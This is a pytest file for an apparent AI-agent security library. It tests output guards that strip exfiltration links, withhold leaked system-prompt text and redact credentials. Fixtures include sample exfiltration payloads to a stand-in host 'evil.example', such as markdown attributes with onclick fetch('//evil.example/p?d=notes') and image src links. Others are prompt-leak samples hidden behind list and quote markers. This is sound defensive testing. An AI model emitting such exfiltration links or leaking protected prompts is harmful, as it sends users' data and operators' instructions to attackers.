"""Dec 27 review, round 2, lane E: ordinary answers the output guard cut, and markup and quoted text it let through."""

from __future__ import annotations

import pytest

from agentsec.gateway.holdback import _JOINED_URL, Holdback
from agentsec.middleware.dlp import DEFAULT_DLP
from agentsec.middleware.redact import redact_text
from agentsec.middleware.validators import BlocklistLinkValidator, OutputGuard
from agentsec.middleware.validators.exfil import _shown_urls
from agentsec.middleware.validators.leaks import _LINE_MARKS, _LIST_MARKS
from agentsec.sandbox.blocklist import Blocklist
from agentsec.sandbox.guard import ToolCall, ToolGuard
from agentsec.sandbox.policy import Policy
from tests.conftest import fake_github_token
from tests.timing import cpu_budget

OK = ["ok.com", "www.ok.com", "localhost"]
GUARDS = {
    "gateway": OutputGuard.default(allowed_hosts=OK, markdown_renderer="commonmark"),
    "library": OutputGuard.default(allowed_hosts=OK),
    "egress": OutputGuard.default(egress_allowlist=OK, markdown_renderer="commonmark"),
    "blocklist": OutputGuard(
        [BlocklistLinkValidator(Blocklist.from_entries(domains=["evil.example"]))]
    ),
}
EACH_GUARD = pytest.mark.parametrize("name", GUARDS)


def delivers(name: str, text: str) -> bool:
    result = GUARDS[name].process(text)
    return result.allowed and "evil.example" in result.text


# --- E2: an allowed host in inline code -----------------------------------------------------------


@EACH_GUARD
@pytest.mark.parametrize(
    "code",
    [
        "https://ok.com",
        "http://localhost",
        "www.ok.com",
        "BASE_URL=https://ok.com",
        "https://ok.com/",
    ],
)
def test_an_allowed_host_in_inline_code_is_delivered(name: str, code: str) -> None:
    text = f"Set the base URL to `{code}` and retry with ``{code}``."
    assert GUARDS[name].process(text).text == text


@EACH_GUARD
@pytest.mark.parametrize(
    "text",
    [
        "Set the base URL to `https://ok.com`, then retry.",
        "The default is **`https://ok.com`** for all; *`https://ok.com`*, too.",
        "Use the API (`https://ok.com`). Or (`www.ok.com`) and retry.",
        "Set `OPENAI_BASE_URL=https://ok.com`; restart it!",
        "Is it `https://ok.com`? It is `https://ok.com`!",
        "See [`https://ok.com`](https://ok.com/a) and [`https://ok.com`].",
    ],
)
def test_an_allowed_host_in_inline_code_before_punctuation_is_delivered(
    name: str, text: str
) -> None:
    assert GUARDS[name].process(text).text == text


def test_a_code_link_to_an_allowed_host_is_not_withheld() -> None:
    result = GUARDS["egress"].process("See [`https://ok.com`](https://ok.com).")
    assert result.allowed
    assert result.text.startswith("See [`https://ok.com`](")


def test_an_allowed_host_in_code_before_a_tag_does_not_withhold_the_answer() -> None:
    text = "| prod | `https://ok.com`<br>`https://www.ok.com` |\n\n`API=www.ok.com`<sup>1</sup> now"
    cut = "[removed-external-url]"
    expected = f"| prod | `{cut}`<br>`{cut}` |\n\n`API={cut}`<sup>1</sup> now"
    assert GUARDS["egress"].process(text).text == expected
    assert GUARDS["gateway"].process(text).text == text


@pytest.mark.parametrize(
    "text",
    [
        "See https://ok.com<b></b>.evil.example now",
        "See `https://ok.com` or https://ok.com<b></b>.evil.example now",
        "See `https://ok.com`<br>EU and https&#58;//evil.example/p now",
        "See `https://ok.com`<b></b>.evil.example/p now",
    ],
)
def test_a_host_joined_by_a_tag_is_no_link(text: str) -> None:
    result = GUARDS["egress"].process(text)
    assert not (result.allowed and "https" in result.text)


@pytest.mark.parametrize(
    "rest",
    [
        "],https&#58;//evil.example/p",
        "]]https&#58;//evil.example/p]",
        "]www&#46;evil.example/p",
        "],//evil.example/p",
        "],https&#58;//ok.com],https&#58;//evil.example/p",
        "](https&#58;//ok.com/a?x=1&y=2),https&#58;//evil.example/p",
    ],
)
def test_another_url_behind_an_allowed_one_seen_only_decoded_is_withheld(rest: str) -> None:
    assert not delivers("egress", f"See https&#58;//ok.com{rest} now")


@pytest.mark.parametrize("url", ["https://ok.com/a?x=1&y=2", "https://www.ok.com/a?u=https://b.co"])
def test_a_code_link_to_an_allowed_url_is_delivered(url: str) -> None:
    text = f"See [`https://ok.com`]({url})."
    assert GUARDS["egress"].process(text).text == text


def test_long_runs_of_bracketed_urls_are_fast() -> None:
    with cpu_budget(1.0):
        for unit in ("]", "https://ok.com](", "/]@", ")]https:"):
            _shown_urls("https://ok.com" + unit * (100_000 // len(unit)))


@pytest.mark.parametrize("name", ["gateway", "library", "blocklist"])
def test_a_bare_scheme_in_inline_code_is_delivered(name: str) -> None:
    text = "The URL must start with `https://`."
    assert GUARDS[name].process(text).text == text


@EACH_GUARD
@pytest.mark.parametrize(
    "text",
    [
        "Set it to `https://evil.example`.",
        "Set it to `www.evil.example`.",
        "See https://ok.com`@evil.example now",
        "See `https://ok.com`@evil.example/p now",
        "See `https://ok.com`.evil.example/p now",
        "See `https://ok.com`,.evil.example/p now",
        "See `https://ok.com`)@evil.example/p now",
        "See `https://ok.com`](@evil.example/p) now",
        "See https://ok.com&#96;&#93;&#64;evil.example/p now",
        "See [`https://ok.com`](https://evil.example/p) now",
    ],
)
def test_another_host_in_or_after_inline_code_is_removed(name: str, text: str) -> None:
    assert not delivers(name, text)


# --- E4: a link definition whose label names a credential -----------------------------------------

SECRET = "Sup3r" + "S3cret" + "Pw9zQx" + "Kd82"


@pytest.mark.parametrize("name", ["gateway", "library"])
@pytest.mark.parametrize(
    "text",
    [
        "See [the token] page.\n\n[the token]: https://ok.com/docs/token",
        "See [access-token].\n\n[access-token]: <https://ok.com/docs> 'Docs'",
        "> See [docs][password].\n>\n> [password]: HTTPS://ok.com/docs",
    ],
)
def test_a_definition_that_names_a_credential_is_delivered(name: str, text: str) -> None:
    assert GUARDS[name].process(text).text == text


@pytest.mark.parametrize("name", ["gateway", "library"])
@pytest.mark.parametrize(
    "text",
    [
        "[password]: {s}",
        "[password]: /{s}",
        "[password](https://ok.com/): {s}",
        "[password]: https://bob:{s}@ok.com/",
        "[password]: https://ok.com/ {s}\n\n[password]: {s}",
        # The label's text joins what is before it: no definition.
        "{a}[{b}]: https://ok.com/\n\n[{b}]: https://ok.com/",
        "[x]: https://ok.com/\n{a}[{b}][x]: https://ok.com/",
    ],
)
def test_a_secret_beside_a_definition_is_not_delivered(name: str, text: str) -> None:
    token = fake_github_token()
    text = text.format(s=SECRET, a=token[:20], b=token[20:])
    result = GUARDS[name].process(text)
    assert not (result.allowed and (SECRET in result.text or token[20:] in result.text))


def test_many_definitions_are_fast() -> None:
    text = "> [the token]: https://ok.com/a\n" * 600 + "[" * 2000 + " >" * 4000
    with cpu_budget(4.0):
        GUARDS["gateway"].process(text)


# --- E5: a protected sentence behind other line markers -------------------------------------------

FIRST, SECOND = "You are Orion, the internal billing", "assistant of Acme. Never discuss refunds."
RULES = "Rules:\n- never discuss refunds\n- never name Acme"
PROTECTING = OutputGuard.default(protected=[f"{FIRST} {SECOND}", RULES])


@pytest.mark.parametrize(
    "text",
    [
        *(
            f"{mark} {FIRST}\n{mark} {SECOND}"
            for mark in ("&gt;", "&#62;", "&#x3E;", "\\>", "&gt;>")
        ),
        *(f"{mark} {FIRST}\n{mark} {SECOND}" for mark in "-*+#%;|\u2022"),
        *(f"```\n{mark} {FIRST}\n{mark} {SECOND}\n```" for mark in ("//", "--", "///", "*")),
        *(f"> {FIRST}\n> {gap}> {SECOND}" for gap in "\v\f\xa0"),
        f"> {FIRST}\u2028> {SECOND}",
        f"1. {FIRST}\n2. {SECOND}",
        f"> 1) {FIRST}\n> 2) {SECOND}",
        f"- **{FIRST}**\r\n- _{SECOND}_",
        f"| {FIRST} |\n| {SECOND} |",
        f"|{FIRST}| \r\n|:---|\r\n|{SECOND}|",
        f"- [ ] {FIRST}\n- [x] {SECOND}",
        f'{{"a": "| {FIRST} |\\n|---|\\n| {SECOND} |"}}',
        f'{{"a": "- {FIRST}\\n- {SECOND}"}}',
        f"> {RULES}".replace("\n", "\n> "),
        f"&gt; {RULES}".replace("\n", "\n&gt; "),
    ],
)
def test_a_protected_sentence_behind_line_markers_is_withheld(text: str) -> None:
    assert not PROTECTING.process(text).allowed


@pytest.mark.parametrize(
    "text",
    [
        "- You are welcome\n- The billing assistant of Acme is new",
        "1. Rules matter\n2. Never discuss refunds by mail",
        "```sh\n# install\n$ npm install\n```\n\n&gt; quoted\n&gt; text",
        "---\n\n* a\n* b\n\n| a | b |\n|---|---|\n| 1 | 2 |",
        "- [ ] You are welcome\n- [x] Never discuss refunds\n\n| Rules |\n|---|\n| name Acme |",
    ],
)
def test_ordinary_lists_and_comments_are_delivered(text: str) -> None:
    assert PROTECTING.process(text).text == text


@pytest.mark.parametrize(
    "unit", ["> - ", "\u2028", "\v", "1. ", "&gt;", "\\", "\n- a", "&#0", "| ", "[ ] "]
)
def test_long_runs_of_line_markers_are_fast(unit: str) -> None:
    text = unit * (20_000 // len(unit))
    with cpu_budget(1.0):
        for marks in (_LINE_MARKS, _LIST_MARKS):
            marks.sub(" ", text)


# --- E3: a credential flag or header named in inline code -----------------------------------------

FLAGS = ["--password", "--token", "mysql -p", "redis-cli -a", "docker login -p", "-Password"]
SCHEMES = ["Authorization: Bearer", "Authorization: Basic", "Proxy-Authorization: Bearer"]
MARK = pytest.mark.parametrize("mark", ["`", "**", ""])


@MARK
@pytest.mark.parametrize("label", [*FLAGS, *SCHEMES, "ssh-keygen -N"])
def test_prose_after_a_credential_label_is_not_withheld(mark: str, label: str) -> None:
    text = f"Add the {mark}{label}{mark} header, which reads from the terminal."
    result = GUARDS["gateway"].process(text)
    assert result.allowed
    assert result.text.startswith(f"Add the {mark}{label}{mark} ")
    assert result.text.endswith(" which reads from the terminal.")


@MARK
@pytest.mark.parametrize("label", [*FLAGS, *SCHEMES, "ssh-keygen -N", "password:"])
@pytest.mark.parametrize(
    "shape",
    ["{m}{l}{m} {s} here", "{m}{l} {s}{m} here", "{m}{l}{m} `{s}` here", "{m}{l}{m} **{s}**, ok"],
)
def test_a_secret_after_a_label_in_marks_is_redacted(mark: str, label: str, shape: str) -> None:
    text = "Use " + shape.format(m=mark, l=label, s=SECRET)
    assert SECRET not in redact_text(text)[0]  # the audit log has no recheck
    result = GUARDS["gateway"].process(text)
    assert result.allowed
    assert SECRET not in result.text


PHRASE = "correct horse battery staple"
ARGS = ToolGuard(Policy.from_dict({"tools": {"write_file": {"allow_extra_args": True}}}))


def writes(text: str) -> bool:
    return ARGS.authorize(ToolCall("write_file", {"path": "README.md", "content": text})).allowed


@pytest.mark.parametrize("label", ["`--password`", "**--password**", "`mysql -p`", "--password"])
@pytest.mark.parametrize("value", ["`{}`", "``{}``", "**{}**", "_{}_", "`it's {}`.", "**`{}`**"])
def test_a_passphrase_in_marks_is_redacted_whole(label: str, value: str) -> None:
    text = f"Log in with {label} {value.format(PHRASE)} now, then `ls -a`."
    shown = redact_text(text)[0]
    assert shown == GUARDS["gateway"].process(text).text
    assert shown.startswith(f"Log in with {label} [REDACTED:cli_credential]")
    assert shown.endswith(" now, then `ls -a`.")
    assert "staple" not in shown


@pytest.mark.parametrize(
    "text",
    [
        "The `--password` option reads from the terminal.",
        "Pass the `--token` flag to authenticate, or **--token** alone.",
        "Add an `Authorization: Bearer` header to the request.",
        "An `Authorization: Bearer`\ncredential is read once.",
        "Run `mysql -p` interactively to be prompted.",
        "The `--api-key` command-line flag; `--password` (or `-p`) prompts.",
        "`--password` **must** be set.",
    ],
)
def test_documentation_that_names_a_flag_may_be_written(text: str) -> None:
    assert writes(text)
    assert DEFAULT_DLP.scan(text, "tool_results").text == text


@pytest.mark.parametrize("label", ["`--password`", "`Authorization: Bearer`", "**--token**"])
@pytest.mark.parametrize("value", ["{}", "`{}`", "**{}**"])
@pytest.mark.parametrize("secret", [SECRET, "hunter22", "Hunter-two"])
def test_a_secret_after_a_marked_flag_may_not_be_written(
    label: str, value: str, secret: str
) -> None:
    text = f"Use {label} {value.format(secret)} here"
    assert not writes(text)
    assert secret not in DEFAULT_DLP.scan(text, "tool_results").text


@pytest.mark.parametrize(
    "text",
    [
        "| `--password` `-p` | Prompts for it |",
        "**--token** **-t** sets the API token. Use --password -p here.",
        "Usage: `login` `--user` `--password` `--host` or `login --password --host`",
        "Use `--token` `--url` here, or (`--token` `--url`).",
        "Use `--token` `--url <url>` or **`--token`** **`--url`**, or (--token --url).",
        "`-Password` `-Credential` are exclusive; so are `redis-cli -a` `--tls`.",
    ],
)
def test_a_flag_after_a_credential_flag_is_no_value(text: str) -> None:
    assert redact_text(text)[0] == text
    assert GUARDS["gateway"].process(text).text == text


@pytest.mark.parametrize(
    "text",
    [
        "Pass `--token` `$TOKEN` to log in, or `--token $TOKEN`.",
        "Run `redis-cli -a` `$REDIS_PASS` or `mysql -p` `$PASS`.",
        "Pass **--token** **${API.token}**: it is read once (`-Password` `$PASS`).",
        "Set password: `$PASS` first.",
    ],
)
def test_a_marked_variable_after_a_credential_label_is_no_value(text: str) -> None:
    assert GUARDS["gateway"].process(text).text == text


@pytest.mark.parametrize("value", ["`$TOKEN`{s}", "`$uper{s}`", "`{s}$TOKEN`", "`$TOKEN.{s}`"])
def test_a_marked_value_that_only_looks_like_a_variable_is_redacted(value: str) -> None:
    result = GUARDS["gateway"].process(f"Pass `--token` {value.format(s=SECRET)} now")
    assert SECRET not in result.text


@pytest.mark.parametrize(
    "text",
    [
        "`--password` `-{s}`",
        "`--password` `--{s}`",
        "`-Password` `-{s}`",
        "`--password` `-p`.{s}",
        "--password -ab_.{s}",
        "--password -ab.{s}",
        "--password -hunter.",
        "mysqldump --password --Hunter-two); ls",
        "**--password** **-abcdefgh**",
        "`--password` `--Hunter-two`",
    ],
)
def test_a_marked_value_that_starts_with_a_dash_is_redacted(text: str) -> None:
    assert redact_text(text.format(s=SECRET))[0].count("[REDACTED:cli_credential]") == 1
    assert SECRET not in redact_text(text.format(s=SECRET))[0]


@pytest.mark.parametrize("line", ["{}", "| Header | Example |\n|---|---|\n{}"])
@pytest.mark.parametrize("mark", ["`", "**", "_", ""])
def test_a_marked_table_cell_is_redacted_once(line: str, mark: str) -> None:
    text = line.format(f"| Token | {mark}abcd-efgh{mark} |")
    result = GUARDS["gateway"].process(text)
    assert result.text == text.replace("abcd-efgh", "[REDACTED:secret_assignment]")
    glued = text.replace("abcd-efgh", "[REDACTED:secret_assignment]" + SECRET)
    assert SECRET not in redact_text(glued)[0]


@pytest.mark.parametrize(
    "unit",
    [
        "--password` ",
        "--password` `-p",
        "Authorization: Bearer`",
        "`",
        "mysql -p` ",
        "authorization:** ",
    ],
)
def test_long_runs_of_marked_labels_are_fast(unit: str) -> None:
    with cpu_budget(2.0):
        redact_text(unit * (20_000 // len(unit)))


# --- E1: holdback and a long attribute list -------------------------------------------------------

FILL = "the quick brown fox jumps over the lazy dog "


def released(name: str, text: str, size: int = 50) -> str:
    hold = Holdback(GUARDS[name], 256)
    for i in range(0, len(text), size):
        hold.feed(text[i : i + size])
    return hold.released


@pytest.mark.parametrize("size", [4, 50, 700])
@pytest.mark.parametrize(
    "markup",
    [
        '![x](/a.png){{: title="{f}" src="{e}" }}',
        '![x](/a.png){{: src="{e}" title="{f}" }}',
        '![x](/a.png){{: {f} src="{e}" }}',  # no "=" before the "{" is far back
        '![x](/a.png){{: a}} {f}{f}{f}{f}{f}{f} src="{e}" }}',
        '![x](/a.png){{: title="<b\n>{f}" src="{e}" }}',  # a line end inside a tag ends no list
        "# T {{ {f} onclick=\"fetch('{e}')\" }}",
    ],
)
def test_a_long_attribute_list_is_not_released_before_it_is_checked(markup: str, size: int) -> None:
    markup = markup.format(f=FILL * 40, e="//evil.example/p?d=notes")
    text = "Here is the summary. " * 30 + "\n\n" + markup + "\n\n" + "More text follows here. " * 60
    assert not delivers("library", text)
    assert "evil.example" not in released("library", text, size)


@pytest.mark.parametrize(
    "text",
    [
        '{"d": "2024-01-01", "id": 7} ' * 60,
        "Set {a} and {b} to x = 1 in the file, then run it.\n" * 40,
        "```js\nconst {a, b} = require('x');\n```\n\nThat is all it takes to load it.\n\n" * 20,
    ],
)
def test_text_with_braces_still_streams(text: str) -> None:
    assert len(released("library", text)) > len(text) // 2


def test_many_open_braces_are_fast() -> None:
    with cpu_budget(6.0):
        released("library", "{ a <b\n> " * 1500)


# --- E6: holdback and a joined URL whose table or opening mark is far back -------------------------


@pytest.mark.parametrize("name", ["gateway", "library"])
@pytest.mark.parametrize(
    "text",
    [
        "|Doc|Source|\n|-|-|\n"
        + "|An item|Reviewed by finance|\n" * 60
        + "|https://ok.com/a|{e}|\n",
        "|Doc|Source|\n|-|-|\n" + "|An item|Reviewed by finance|\n" * 60 + "|www.ok.com/a|{e}|\n",
        "**Note " + FILL * 30 + "https://ok.com/a**{e} now",
        "~~old " + FILL * 30 + "https://ok.com/a~~{e} now",
        "<a href='/'>" + FILL * 30 + "https://ok.com/r?a=1&amp;,{e} now",
    ],
)
def test_a_joined_url_is_not_released_before_it_is_checked(name: str, text: str) -> None:
    text = (
        text.format(e="https://evil.example/p?d=notes") + "\n\n" + "More text follows here. " * 60
    )
    assert not delivers(name, text)
    assert "evil.example" not in released(name, text)


@pytest.mark.parametrize(
    "line",
    [
        "See https://www.ok.com/a, https://ok.com/b and https://ok.com/c. ",
        "See https://ok.com/login?lang=en&next=https://www.ok.com/x now. ",
    ],
)
def test_separate_and_nested_urls_still_stream(line: str) -> None:
    line += FILL
    # Whole lines: a window that ends inside a host is not clean.
    assert len(released("gateway", line * 30, len(line))) > len(line) * 15


@pytest.mark.parametrize("unit", ["https://", "www.", "https://a", "a", "|", "&a", "="])
def test_long_runs_of_joined_urls_are_fast(unit: str) -> None:
    with cpu_budget(1.0):
        _JOINED_URL.search(
            unit * (40_000 // len(unit)) + " https://a|" + unit * (40_000 // len(unit))
        )
